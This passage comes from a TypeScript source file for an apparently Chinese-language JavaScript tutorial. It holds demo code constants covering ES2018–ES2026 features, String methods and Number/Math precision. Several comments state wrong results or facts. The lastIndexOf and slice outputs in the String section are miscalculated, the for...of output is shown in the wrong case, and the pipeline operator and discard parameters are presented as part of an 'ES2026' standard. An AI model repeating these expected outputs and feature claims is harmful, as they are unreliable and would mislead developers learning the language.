  console.log('命名分组:', match.groups.year, match.groups.month, match.groups.day)
  // "2026", "07", "29"
}

// 正则解构赋值
const re2 = /(?<y>\\d{4})-(?<m>\\d{2})-(?<d>\\d{2})/
const { y, m, d } = '2026-07-29'.match(re2)?.groups ?? {}
console.log('解构:', y, m, d)                                     // "2026", "07", "29"

// ═══ ⑥ 正则增强：后行断言（Look-behind） ═══
const price = '¥99.99 $49.99'
console.log('¥前面的数字:', price.match(/(?<=¥)\\d+/)?.[0])       // "99"
console.log('$前面的数字:', price.match(/(?<=\\$)\\d+/)?.[0])     // "49"
// 前行断言（原支持）：(?=...)、先行否定断言：(?!...)
// 后行断言（ES2018 新）：(?<=...)、(?<!...)

// ═══ ⑦ 模板字面量修订 ═══
// 转义序列更宽松（\\u{...} 在非法时不再报错，作为字面字符串）

console.log('✅ ES2018 特性完成')`

const codeS4_5 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2019 — flat/flatMap / fromEntries / 可选catch / Symbol    ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① Array.flat() / flatMap() — 数组扁平化 ═══

// flat(depth?) — 拉平嵌套数组
const nested = [1, [2, [3, [4, [5]]]]]
console.log('flat(1):', nested.flat(1))       // [1, 2, [3, [4, [5]]]]
console.log('flat(2):', nested.flat(2))       // [1, 2, 3, [4, [5]]]
console.log('flat(3):', nested.flat(3))       // [1, 2, 3, 4, [5]]
console.log('flat(Infinity):', nested.flat(Infinity)) // [1,2,3,4,5] 任意深度

// 自动去除空位
console.log('flat去空:', [1, 2, , 4, , 5].flat()) // [1, 2, 4, 5]

// flatMap — map + flat(1) 合体
const words = ['hello world', 'foo bar']
const result = words.flatMap(s => s.split(' '))
console.log('flatMap:', result)                // ['hello','world','foo','bar']
// 等价于 words.map(s => s.split(' ')).flat(1)

// 实战：flatMap 常用于过滤 + 映射
const nums = [1, 2, 3, 4, 5]
const evensDoubled = nums.flatMap(n => n % 2 === 0 ? [n * 2] : [])
console.log('过滤+映射:', evensDoubled)        // [4, 8, 10]
// 等价于 nums.filter(n=>n%2===0).map(n=>n*2) 但只用一次遍历

// ═══ ② Object.fromEntries — 键值对数组→对象 ═══
// 是 Object.entries 的逆操作
const entries: [string, number][] = [['a', 1], ['b', 2], ['c', 3]]
const obj = Object.fromEntries(entries)
console.log('fromEntries:', obj)               // { a:1, b:2, c:3 }

// 实战场景：Map → Object
const map = new Map([['key1', 'val1'], ['key2', 'val2']])
console.log('Map→Object:', Object.fromEntries(map))

// 实战场景：对象过滤/转换（链式处理）
const scores = { 张三: 88, 李四: 92, 王五: 75, 赵六: 60 }
const passed = Object.fromEntries(
  Object.entries(scores)
    .filter(([, s]) => s >= 80)          // 过滤及格者
    .map(([name, score]) => [name, score + 5])  // 每人加5分
)
console.log('及格+加分:', passed)           // { 张三:93, 李四:97 }

// ═══ ③ String.trimStart / trimEnd ═══
const str = '   Hello World   '
console.log('trimStart:', \`"\${str.trimStart()}"\`)      // "Hello World   "
console.log('trimEnd:', \`"\${str.trimEnd()}"\`)          // "   Hello World"
// 别名：trimLeft / trimRight

// ═══ ④ catch 参数可选 ═══
// 不需要用 error 时可以不写参数
try {
  JSON.parse('{invalid}')
} catch {  // ✅ ES2019: 无需 (err)，直接 catch
  console.log('JSON 解析失败（不需要 err 对象）')
}
// 传统写法：catch(err) { /* err 未使用但必须声明 */ }

// ═══ ⑤ Symbol.description — 获取 Symbol 描述 ═══
const sym1 = Symbol('用户ID')
const sym2 = Symbol('订单号')
// 旧方式：sym1.toString() → "Symbol(用户ID)"
console.log('description:', sym1.description)     // "用户ID"（直接获取）
// 比 toString().slice(7, -1) 优雅多了

// ═══ ⑥ JSON.parse 改进 ═══
// JSON 对 \\u2028（行分隔符）和 \\u2029（段分隔符）的解析更安全

// ═══ ⑦ Array.sort() 稳定排序 ═══
// ES2019 之前，sort() 在不同引擎中稳定性不确定
// 现在强制使用稳定排序（相等的元素保持原顺序）
const items = [
  { name: '张三', grade: 3 },
  { name: '李四', grade: 2 },
  { name: '王五', grade: 3 },
]
items.sort((a, b) => a.grade - b.grade)
// 稳定：grade=3的项，张三始终在王五前面
console.log('稳定排序:', items.map(i => i.name))

console.log('✅ ES2019 特性完成')`

const codeS4_6 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ⭐ ES2020 重磅实用特性                                      ║
 * ║  可选链 ?. / 空值合并 ?? / BigInt / 动态import / globalThis   ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ── ① 可选链操作符 ?. — 安全深层读取 ──
const data = { user: { profile: { name: '小明', city: '北京' } } }
console.log('可选链 city:', data?.user?.profile?.city)           // "北京"
console.log('可选链 zip:', (data as any)?.user?.address?.zip)   // undefined（不报错！）
// 等价: data && data.user && data.user.profile && data.user.profile.city

// 可选链访问数组元素和方法调用
const arr: number[] | null = null
console.log('arr?.[0]:', arr?.[0])          // undefined
const fn: Function | null = null
console.log('fn?.():', fn?.())              // undefined

// ── ② 空值合并 ?? — 只过滤 null/undefined ──
// 对比 ||（假值过滤）vs ??（空值过滤）
console.log('0 || 10:', 0 || 10)            // 10（0是假值）
console.log('0 ?? 10:', 0 ?? 10)            // 0（保留0！）
console.log("'' ?? '空':", '' ?? '空')       // ''
console.log('false ?? true:', false ?? true) // false
console.log('null ?? 10:', null ?? 10)      // 10
console.log('undefined ?? 10:', undefined ?? 10) // 10

// ── ③ BigInt — 任意精度整数 ──
const maxSafe = Number.MAX_SAFE_INTEGER     // 9007199254740991
console.log('MAX_SAFE:', maxSafe)
const big = 9007199254740993n               // 超出安全范围
console.log('BigInt 加法:', big + 2n)       // 9007199254740995n
// ⚠️ 不能与 Number 混合: big + 1 // ❌ TypeError

// ── ④ 动态 import() — 按需加载 ──
// const module = await import('./heavy.js')
// 应用：路由懒加载、条件加载 polyfill

// ── ⑤ globalThis — 统一的全局对象 ──
console.log('globalThis:', typeof globalThis)   // "object"
// 浏览器: window === globalThis
// Node.js: global === globalThis
// Web Worker: self === globalThis

// ── ⑥ Promise.allSettled — 等全部完成 ──
// await Promise.allSettled([p1, p2, p3])
// 返回: [{status:'fulfilled',value:...}, {status:'rejected',reason:...}]

// ── ⑦ String.matchAll — 完整正则匹配 ──
const text = 'test1 test2 test3'
const matches = text.matchAll(/(test)(\\d)/g)
for (const m of matches) {
  console.log('matchAll:', m[0], '| 分组1:', m[1], '| 分组2:', m[2])
}

// ── ⑧ 顶层 await — 模块中直接使用 await ──
// 在 ES Module (.mjs 或 type="module") 中，顶层可直接 await
// const resp = await fetch('https://api.example.com/data')
// const data = await resp.json()
// 无需包裹在 async 函数中！
// ⚠️ 只在 ESM 模块中可用，CommonJS 不支持

console.log('✅ ES2020 特性完成')`

const codeS4_7 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2021 — 逻辑赋值 / replaceAll / WeakRef / 数字分隔符        ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ── ① 逻辑赋值运算符 ||= &&= ??= ──
let a = 0
a ||= 60    // a 为假值 → 赋新值
console.log('||=:', a) // 60

let b = 0
b ??= 60    // 仅 null/undefined 时赋值
console.log('??=:', b) // 0（保留0！）

let c = 1
c &&= 99    // c 为真值 → 赋新值
console.log('&&=:', c) // 99

// 实战：表单默认值
// user.name ||= '匿名用户'
// config.timeout ??= 5000

// ── ② String.replaceAll — 全局替换 ──
const str = 'a-b-c-d'
console.log('replaceAll:', str.replaceAll('-', '/')) // "a/b/c/d"
// 对比旧写法: str.replace(/-/g, '/')

// ── ③ 数字分隔符 _ — 提升可读性 ──
const billion = 1_000_000_000    // 10亿
const hex = 0xFF_EE_DD           // 十六进制
console.log('数字分隔:', billion, '=', 1e9)

// ── ④ Promise.any — 第一个成功的 ──
// 只要有一个 resolve 就返回该值
// 全 reject 才报 AggregateError
// Promise.any([fetch(url1), fetch(url2)])

// ── ⑤ WeakRef — 弱引用对象 ──
let strongObj: object | null = { data: 'large' }
const weakRef = new WeakRef(strongObj)
console.log('WeakRef get:', weakRef.deref()) // 有强引用时能获取
strongObj = null  // 失去强引用
// 下次 GC 时，weakRef.deref() 可能返回 undefined
// ⚠️ 行为不确定，不推荐在业务代码中使用

// ── ⑥ FinalizationRegistry — GC 回调 ──
const registry = new FinalizationRegistry((heldValue) => {
  console.log('对象被回收:', heldValue)
})
let obj: object | null = {}
registry.register(obj, 'myObject')
obj = null  // GC 后触发回调

console.log('✅ ES2021 特性完成')`

const codeS4_8 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2022 — #私有字段 / top-level await in class / Object.hasOwn║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ── ① class 私有字段 # — 真正的私有 ──
class BankAccount {
  #balance = 0              // 私有实例字段
  static #count = 0         // 私有静态字段

  constructor(public owner: string) {
    BankAccount.#count++
  }

  deposit(amount: number) {
    this.#balance += amount
    return this.#balance
  }

  #privateMethod() {         // 私有方法
    return \`余额: \${this.#balance}\`
  }

  getStatement() {
    return this.#privateMethod()
  }

  static get totalAccounts() {
    return BankAccount.#count
  }
}
const acc = new BankAccount('张三')
acc.deposit(1000)
console.log('私有字段 余额:', acc.deposit(500)) // 1500
console.log('私有方法调用:', acc.getStatement()) // "余额: 1500"
// acc.#balance  // ❌ SyntaxError: Private field
// acc.#privateMethod()  // ❌ 外部不可访问
console.log('静态私有:', BankAccount.totalAccounts) // 1

// ── ② 类字段声明（无需 constructor） ──
class User {
  name = '匿名'              // 直接初始化
  readonly id: number
  #secret = 'hidden'         // 私有+直接初始化

  constructor(id: number, name?: string) {
    this.id = id
    if (name) this.name = name
  }
}
console.log('类字段:', new User(1, '李四').name) // "李四"

// ── ③ Object.hasOwn — 安全检测自有属性 ──
const obj = Object.create(null)  // 无原型对象
// obj.hasOwnProperty('foo')     // ❌ TypeError! 没有该方法
console.log('hasOwn:', Object.hasOwn(obj, 'foo')) // false ✅ 安全
console.log('hasOwn:', Object.hasOwn({ a: 1 }, 'a')) // true
// 替代 obj.hasOwnProperty() 和 Object.prototype.hasOwnProperty.call()

// ── ④ at() 方法 — 支持负索引 ──
const arr = [10, 20, 30, 40, 50]
console.log('at(-1):', arr.at(-1))          // 50（最后一个）
console.log('at(-2):', arr.at(-2))          // 40
console.log('字符串 at:', 'hello'.at(-1))    // "o"

// ── ⑤ Error.cause — 错误链 ──
try {
  try { throw new Error('底层错误') }
  catch (e: any) {
    throw new Error('上层操作失败', { cause: e })
  }
} catch (e: any) {
  console.log('错误原因:', e.cause?.message) // "底层错误"
}

console.log('✅ ES2022 特性完成')`

const codeS4_9 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2023 — 不可变数组五兄弟 + findLast 全家桶                  ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

const original = [3, 1, 4, 1, 5, 9, 2, 6]
console.log('原始数组:', original)

// ── ① toSorted — 排序（返回新数组） ──
const sorted = original.toSorted((a, b) => a - b)
console.log('toSorted:', sorted)     // [1, 1, 2, 3, 4, 5, 6, 9]
console.log('原数组不变:', original) // [3, 1, 4, 1, 5, 9, 2, 6] ✅

// ── ② toReversed — 反转（返回新数组） ──
const rev = original.toReversed()
console.log('toReversed:', rev)       // [6, 2, 9, 5, 1, 4, 1, 3]
console.log('原数组不变:', original)  // ✅

// ── ③ toSpliced(start, deleteCount?, ...items) ──
const spliced = original.toSpliced(2, 3, 'X', 'Y')
console.log('toSpliced:', spliced)    // [3, 1, 'X', 'Y', 9, 2, 6]
console.log('原数组不变:', original)  // ✅

// ── ④ with(index, value) — 替换单个元素 ──
const replaced = original.with(3, 99)
console.log('with(3,99):', replaced)  // [3, 1, 4, 99, 5, 9, 2, 6]
console.log('原数组不变:', original)  // ✅

// ── ⑤ findLast / findLastIndex — 从后往前找 ──
const nums = [2, 4, 6, 8, 10]
console.log('findLast 偶数:', nums.findLast(n => n % 2 === 0))     // 10
console.log('findLastIndex:', nums.findLastIndex(n => n < 5))       // 1

// ── 对比：传统的 splice/reverse/sort 改变原数组 ──
const mutable = [1, 2, 3]
mutable.reverse()
console.log('reverse 改变原数组:', mutable) // [3, 2, 1]

// 💡 不可变方法的实际价值：
// - React/Vue 的状态管理中，需要新数组触发更新
// - 函数式编程风格
// - 避免意外的副作用

// ── ⑥ Hashbang (#!/usr/bin/env node) — 脚本识别 ──
// Node.js 脚本文件第一行可加 #! 声明解释器
// #!/usr/bin/env node
// console.log('Hello from Node script!')
// ES2023 正式标准化，不再被当作语法错误

console.log('✅ ES2023 不可变数组方法完成')`

const codeS4_10 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2024 — Promise.withResolvers / Object.groupBy / Set运算     ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ── ① Promise.withResolvers() — 优雅创建可控 Promise ──
// 对比传统写法：
// let resolveFn: Function
// const p = new Promise(r => { resolveFn = r })
// ✅ 新写法：更清晰
const { promise, resolve, reject } = Promise.withResolvers<string>()
setTimeout(() => resolve('withResolvers 完成!'), 50)
// promise.then(console.log)

// ── ② Object.groupBy / Map.groupBy — 数组分组 ──
const students = [
  { name: '张三', grade: 'A' },
  { name: '李四', grade: 'B' },
  { name: '王五', grade: 'A' },
  { name: '赵六', grade: 'C' },
  { name: '孙七', grade: 'B' },
]
const grouped = Object.groupBy(students, s => s.grade)
console.log('groupBy:')
console.log('  A级:', grouped.A?.map(s => s.name).join(', ')) // 张三, 王五
console.log('  B级:', grouped.B?.map(s => s.name).join(', ')) // 李四, 孙七
console.log('  C级:', grouped.C?.map(s => s.name).join(', ')) // 赵六

// ── ③ Set 集合运算（交集/并集/差集/对称差集） ──
const setA = new Set([1, 2, 3, 4])
const setB = new Set([3, 4, 5, 6])

console.log('交集:', setA.intersection(setB))       // Set {3, 4}
console.log('并集:', setA.union(setB))               // Set {1,2,3,4,5,6}
console.log('差集:', setA.difference(setB))          // Set {1, 2}
console.log('对称差集:', setA.symmetricDifference(setB)) // Set {1,2,5,6}
console.log('子集判断:', setA.isSubsetOf(setB))      // false
console.log('超集判断:', setA.union(setB).isSupersetOf(setA)) // true

// ── ④ Array.fromAsync — 异步类数组转换 ──
// const asyncIterable = {
//   async *[Symbol.asyncIterator]() {
//     yield Promise.resolve(1)
//     yield Promise.resolve(2)
//     yield Promise.resolve(3)
//   }
// }
// const arr = await Array.fromAsync(asyncIterable)
// console.log('fromAsync:', arr) // [1, 2, 3]

console.log('✅ ES2024 特性完成')`

const codeS4_11 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2025 — Iterator Helpers / Float16Array                     ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ── ① Iterator Helpers — 懒求值管道处理 ──
// 与 Array.map/filter 的区别：不创建中间数组（内存友好）
const nums = [1, 2, 3, 4, 5, 6, 7, 8]

// Iterator 链式操作（懒求值）
// const result = nums
//   .values()                          // 获取 Iterator
//   .filter(n => n % 2 === 0)          // 过滤偶数（不创建数组）
//   .map(n => n * 2)                    // 映射（不创建数组）
//   .take(3)                             // 只取前3个
//   .toArray()                           // 最终转为数组
// console.log('Iterator helpers:', result) // [4, 8, 12]

// Iterator 方法大全：
// .map(fn) .filter(fn) .take(n) .drop(n)
// .flatMap(fn) .reduce(fn, init)
// .toArray() .forEach(fn) .some(fn) .every(fn) .find(fn)

// 性能对比（大数据量时差异巨大）：
// const big = Array.from({ length: 1000000 }, (_, i) => i)
// // ❌ 极端低效：每次都创建新数组
// big.map(fn1).filter(fn2).map(fn3)
// // ✅ 高效懒求值：只在最后 toArray 时遍历一次
// big.values().map(fn1).filter(fn2).map(fn3).toArray()

// ── ② Float16Array — 16位浮点类型数组 ──
// 场景：WebGL/机器学习（半精度可节省一半内存）
// const buf = new Float16Array(1024)
// 精度较低但内存占用小，适合 GPU 数据

// ── ③ 解构支持正则匹配分组 ──
const date = '2026-07-29'
const re = /(?<year>\\d{4})-(?<month>\\d{2})-(?<day>\\d{2})/
const { year, month, day } = date.match(re)!.groups!
console.log('正则解构:', year, month, day) // "2026", "07", "29"

console.log('✅ ES2025 特性完成')`

const codeS4_12 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🆕 ES2026 最新标准 — 管道运算符 / Temporal / 可弃参数        ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ── ① 管道运算符 |> — 函数式链式调用 ──
// 替代深层嵌套：fn3(fn2(fn1(data)))
const double = (x: number): number => x * 2
const addOne = (x: number): number => x + 1
const square = (x: number): number => x * x

// 传统嵌套写法（从内往外读，不直观）
const traditional = square(addOne(double(5)))
console.log('传统嵌套:', traditional) // 121

// ✅ 管道写法（从左往右读，清晰）
// const piped = 5 |> double |> addOne |> square
// console.log('管道写法:', piped) // 121
// 读法: 5 → 翻倍 → 加1 → 平方 = 121

// 管道 + await:
// const data = await url |> fetch |> r => r.json()

// ── ② Temporal API — 彻底替代 Date ──
// Date 的痛点：可变、月份从0开始、时区混乱、解析不一致
// Temporal 不可变！每个操作返回新对象

// Temporal.Now.instant()                    // 纳秒精度时间戳
// Temporal.Now.zonedDateTimeISO('Asia/Shanghai') // 带时区时间
// Temporal.PlainDate.from('2026-07-29')     // 纯日期（无时区）
// Temporal.PlainTime.from('14:30:00')       // 纯时间
// Temporal.PlainDateTime.from('2026-07-29T14:30:00') // 日期+时间
// Temporal.Duration.from({ days: 30 })      // 时间间隔

// 日期算术（返回新对象！）
// const today = Temporal.PlainDate.from('2026-07-29')
// today.add({ days: 30 })      // 2026-08-28（新对象）
// today.subtract({ months: 1 }) // 2026-06-29
// today.since(Temporal.PlainDate.from('2026-01-01'))
//   // Duration { months: 6, weeks: 3, days: 6 }

// 日期比较
// Temporal.PlainDate.compare(d1, d2)  // -1 / 0 / 1

// 时区转换
// const beijing = Temporal.ZonedDateTime.from('2026-07-29T14:30[Asia/Shanghai]')
// const ny = beijing.withTimeZone('America/New_York')

// 格式化
// today.toLocaleString('zh-CN', { weekday: 'long', year: 'numeric' })

// ── ③ 可弃参数 _ — 语义化占位 ──
// 场景：Array.map 只需要索引不需要值
const arr = ['a', 'b', 'c']
arr.forEach((_: string, i: number) => console.log(\`索引 \${i}\`))
// _ = 明确表示"这个参数我用不到"，增强可读性

// ── ④ Array/Map.groupBy — 已随 ES2024 正式标准化 ──
// 数组分组一行代码
const items = [1, 2, 3, 4, 5, 6]
const parity = Object.groupBy(items, n => n % 2 === 0 ? '偶' : '奇')
console.log('groupBy:', parity)
// { 奇: [1,3,5], 偶: [2,4,6] }

console.log('✅ ES2026 最新特性完成')`

const codeS4_practice = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 4 配套实操 — ES2015~ES2026 综合实战                  ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ 任务1：用 ES2023 不可变方法重构数据 ═══
const users = [
  { name: '张三', age: 28, active: true },
  { name: '李四', age: 35, active: false },
  { name: '王五', age: 22, active: true },
  { name: '赵六', age: 30, active: false },
]

// ✅ ES2023 不可变方式（所有操作不改变原数组）
const result = users
  .filter(u => u.active)                     // 筛选活跃用户
  .toSorted((a, b) => a.age - b.age)         // 按年龄排序（新数组）
  .toReversed()                                // 反转（新数组）
  .map(u => ({ ...u, level: u.age > 25 ? 'senior' : 'junior' })) // 加字段

console.log('ES2023 重构:')
result.forEach(u => console.log(\`  \${u.name}, \${u.age}岁, \${u.level}\`))

// ═══ 任务2：可选链 + 空值合并实战 ═══
function getUserCity(user: any): string {
  // ❌ 旧写法: user && user.profile && user.address && user.address.city || '未知'
  // ✅ 新写法: 一行搞定
  return user?.profile?.address?.city ?? '未知'
}
console.log('getUserCity 完整:', getUserCity(users[0]))       // "未知"（没这个字段）
console.log('getUserCity null:', getUserCity(null))           // "未知"
console.log('getUserCity 有值:', getUserCity({ profile: { address: { city: '北京' } } })) // "北京"

// ═══ 任务3：用 Object.groupBy 分组统计 ═══
const fruits = [
  { name: '苹果', category: '水果', price: 5 },
  { name: '香蕉', category: '水果', price: 3 },
  { name: '白菜', category: '蔬菜', price: 2 },
  { name: '橘子', category: '水果', price: 4 },
  { name: '萝卜', category: '蔬菜', price: 1 },
]
const byCategory = Object.groupBy(fruits, f => f.category)
console.log('groupBy 分组:')
for (const [cat, items] of Object.entries(byCategory)) {
  const total = items!.reduce((s, i) => s + i.price, 0)
  console.log(\`  \${cat}: \${items!.map(i => i.name).join(',')}, 总价\${total}\`)
}

// ═══ 任务4：用 ES2023 不可变方法实现翻转表格 ═══
const matrix = [
  [1, 2, 3],
  [4, 5, 6],
  [7, 8, 9],
]
// 矩阵转置（行列互换）
const numCols = matrix[0].length
const transposed = Array.from(
  { length: numCols },
  (_, i) => matrix.map(row => row[i])
)
console.log('矩阵转置:', transposed)
// [[1,4,7], [2,5,8], [3,6,9]]

// ═══ 任务5：BigInt 安全大数计算 ═══
// ❌ Number 溢出
console.log('Number 溢出:', 9999999999999999) // 10000000000000000（精度丢失！）
// ✅ BigInt 安全
const bigNum = 9999999999999999n
console.log('BigInt 精确:', bigNum + 1n)       // 10000000000000000n

console.log('✅ 阶段 4 综合实操完成')`

const codeS4_meta = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🏁 ES 全阶段配套任务 — 三大方向：实操 / 语法糖溯源 / 重构      ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══════════════════ 任务1：每个新特性 3+ 实操案例 ═══════════════════

// 示例1: ES2015 解构 — 至少3种场景练习
// ① API 响应解构
// const { code, data: { users, total } } = response
// ② 函数参数解构
// function UserCard({ name, age, avatar = 'default.png' }) { return \`...\` }
// ③ 深层嵌套解构
// const { user: { profile: { address: { city } } } } = response

// 示例2: ES2020 可选链 — 至少3种场景练习
// ① API 数据安全读取
// const city = apiData?.result?.user?.address?.city ?? '未知'
// ② 数组安全访问
// const firstItem = data?.items?.[0]?.name
// ③ 方法安全调用
// const result = handler?.process?.(input)

// 示例3: ES2023 toSorted — 至少3种场景练习
// ① 数字排序（新数组）
// const sorted = items.toSorted((a, b) => a.price - b.price)
// ② 中文排序
// const sorted = names.toSorted((a, b) => a.localeCompare(b, 'zh'))
// ③ 多级排序
// const sorted = items.toSorted((a, b) => a.grade - b.grade || a.name.localeCompare(b.name))

// ═══════════════════ 任务2：区分语法糖 vs 底层实现 ═══════════════════

// ── async/await（语法糖） → 底层：Generator + Promise ──
// async function fn() {
//   const result = await promise
// }
// 等价于：
// function fn() {
//   return spawn(function*() {
//     const result = yield promise
//   })
// }
// 其中 spawn 是自动执行器（co 库的核心）

// ── class（语法糖） → 底层：原型链 ──
class Animal {
  constructor(name) { this.name = name }
  speak() { return \`\${this.name} 叫了一声\` }
}
// 等价于（ES5 原型实现）：
function AnimalOld(name: string) {
  this.name = name
}
AnimalOld.prototype.speak = function() {
  return this.name + ' 叫了一声'
}

// ── for...of（语法糖） → 底层：Symbol.iterator ──
// for (const val of iterable) { }
// 等价于：
// const iterator = iterable[Symbol.iterator]()
// let result = iterator.next()
// while (!result.done) {
//   const val = result.value
//   // ... 循环体
//   result = iterator.next()
// }

// ── 展开运算符 ...（语法糖） → 底层：遍历 + 赋值 ──
// [...arr]
// 等价于：
// const result = []
// for (const item of arr) { result.push(item) }

// ── 模板字符串 \`\${}\`（语法糖） → 底层：字符串拼接 ──
// \`你好\${name}\`
// 等价于：'你好' + name

// ═══════════════════ 任务3：用最新 ES 语法重构旧代码 ═══════════════════

// ❌ ES5 时代的写法
const users = [
  { name: '张三', age: 28, active: true, city: '北京' },
  { name: '李四', age: 35, active: false, city: '上海' },
  { name: '王五', age: 22, active: true, city: '北京' },
  { name: '赵六', age: 30, active: true, city: '深圳' },
  { name: '孙七', age: 45, active: false, city: '上海' },
]

// 需求：筛选活跃用户 → 按年龄降序 → 提取名字 → 取前3
// ❌ ES5 写法
var activeUsers1 = users.filter(function(u: any) { return u.active })
activeUsers1.sort(function(a: any, b: any) { return b.age - a.age })
var names1 = activeUsers1.slice(0, 3).map(function(u: any) { return u.name })
console.log('ES5结果:', names1) // ["赵六","张三","王五"]

// ✅ ES2026 最新写法
const top3 = users
  .filter(u => u.active)
  .toSorted((a, b) => b.age - a.age)
  .slice(0, 3)
  .map(u => u.name)
console.log('ES2023+结果:', top3) // ["赵六","张三","王五"]

// 需求2：按城市分组统计
// ❌ ES5 写法
var cityGroup: Record<string, any[]> = {}
for (var i = 0; i < users.length; i++) {
  var u = users[i]
  if (!cityGroup[u.city]) cityGroup[u.city] = []
  cityGroup[u.city].push(u)
}
// ✅ ES2024 最新写法
const cityGroup2 = Object.groupBy(users, u => u.city)
// 一行替代5行！且不创建闭包，无 var 提升问题

// ═══════════════════ 重构检查清单 ═══════════════════

// ✅ var → const/let（永不使用 var）
// ✅ for(;;) → for...of / .forEach / .map / .filter
// ✅ function() {} → 箭头函数（非方法场景）
// ✅ if(a && a.b && a.b.c) → a?.b?.c
// ✅ x = x || default → x = x ?? default（区分假值和空值）
// ✅ Object.assign → 对象展开 { ...obj }
// ✅ arguments → ...rest 剩余参数
// ✅ hasOwnProperty.call() → Object.hasOwn()
// ✅ .reverse() → .toReversed()
// ✅ .sort() → .toSorted()
// ✅ .splice() → .toSpliced()
// ✅ .concat() → 数组展开 [...a, ...b]
// ✅ new Promise(resolve => { let r = resolve }) → Promise.withResolvers()
// ✅ if (arr.indexOf(x) !== -1) → arr.includes(x)
// ✅ \`\${x}\` 字符串拼接 → 模板字符串 \`\${x}\`
// ✅ class 原型函数 → class 语法糖
// ✅ try { await } catch(err) { } → try { await } catch { }

console.log('✅ ES 全阶段配套任务 — 三大方向完成')`

// ==================== 阶段 5：内置对象深度 代码常量 ====================

const codeS5_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  String — 不可变的字符序列，所有方法返回新字符串               ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

const str = '  Hello JavaScript World  '

// ═══ ① 大小写转换 ═══
console.log('toUpperCase:', str.toUpperCase())       // "  HELLO JAVASCRIPT WORLD  "
console.log('toLowerCase:', str.toLowerCase())       // "  hello javascript world  "

// ═══ ② 去空白 ═══
console.log('trim():', \`"\${str.trim()}"\`)           // "Hello JavaScript World"
console.log('trimStart():', \`"\${str.trimStart()}"\`) // "Hello JavaScript World  "
console.log('trimEnd():', \`"\${str.trimEnd()}"\`)     // "  Hello JavaScript World"

// ═══ ③ 子串查找 ═══
console.log("indexOf('Java'):", str.indexOf('Java'))             // 8
console.log("lastIndexOf('l'):", str.lastIndexOf('l'))           // 12
console.log('includes():', str.includes('Script'))               // true
console.log("startsWith('  He'):", str.startsWith('  He'))       // true
console.log("endsWith('d  '):", str.endsWith('d  '))             // true

// ═══ ④ 子串提取 ═══
console.log('slice(2, 10):', \`"\${str.slice(2, 10)}"\`)          // "Hello J"（支持负索引）
console.log('substring(2, 10):', \`"\${str.substring(2, 10)}"\`)  // "Hello J"
console.log('slice(-5):', \`"\${str.slice(-5)}"\`)               // "d  "（倒数5个）

// ═══ ⑤ 替换 ═══
console.log("replace('World', 'ES5'):", str.replace('World', 'ES5'))
// replaceAll（ES2021）
console.log("replaceAll('l', 'L'):", 'hello'.replaceAll('l', 'L')) // "heLLo"

// ═══ ⑥ 分割与拼接 ═══
console.log('split:', 'a,b,c'.split(','))         // ['a', 'b', 'c']
console.log('split 限制2:', 'a,b,c,d'.split(',', 2)) // ['a', 'b']
console.log('charAt(1):', str.charAt(1))           // ' '
console.log("'ab'.concat('cd','ef'):", 'ab'.concat('cd', 'ef')) // "abcdef"

// ═══ ⑦ 填充（ES2017） ═══
console.log("'5'.padStart(3,'0'):", '5'.padStart(3, '0'))   // "005"
console.log("'5'.padEnd(3,'0'):", '5'.padEnd(3, '0'))       // "500"

// ═══ ⑧ 把字符串当数组 ═══
console.log('[..."hi"]:', [...'hi'])               // ['h', 'i']
console.log("for...of:")
for (const ch of 'JS') console.log('  ', ch)       //  j  s

// 💡 字符串不可变
let s = 'hello'
s[0] = 'H'        // 静默失败（非严格模式）
console.log(s)    // "hello" — 没变！

console.log('✅ String 方法汇总')`

const codeS5_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Number & Math — IEEE754 浮点数精度问题 + 常用数学方法         ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 浮点精度：IEEE754 双精度（64位） ═══
// 0.1 和 0.2 在二进制中是无限循环小数
console.log('0.1 + 0.2:', 0.1 + 0.2)                         // 0.30000000000000004
console.log('0.1 + 0.2 === 0.3:', 0.1 + 0.2 === 0.3)         // false

// 🔧 解决方案：
// 1. 转为整数计算
console.log('修复1:', (0.1 * 10 + 0.2 * 10) / 10)            // 0.3
// 2. toFixed 截断（返回字符串）
console.log('修复2:', (0.1 + 0.2).toFixed(1))                 // "0.3"
// 3. Number.EPSILON 比较（误差容忍）
console.log('修复3:', Math.abs(0.1 + 0.2 - 0.3) < Number.EPSILON) // true

// ═══ ② 特殊值 ═══
console.log('NaN:', Number('abc'))            // NaN
console.log('NaN === NaN:', NaN === NaN)      // false（唯一自身不等的值）
console.log('isNaN():', isNaN('abc'))         // true（会强制转Number）
console.log('Number.isNaN():', Number.isNaN('abc')) // false（不转换，更严格）
console.log('Infinity:', 1 / 0)               // Infinity
console.log('-Infinity:', -1 / 0)             // -Infinity
console.log('Number.MAX_SAFE_INTEGER:', Number.MAX_SAFE_INTEGER) // 9007199254740991
console.log('Number.MAX_VALUE:', Number.MAX_VALUE)               // 1.79e+308

// ═══ ③ 进制转换 ═══
console.log('parseInt:', parseInt('1010', 2))          // 10（二进制→十进制）
console.log('parseInt:', parseInt('FF', 16))            // 255（十六进制）
console.log('toString:', (255).toString(2))             // "11111111"（转二进制）
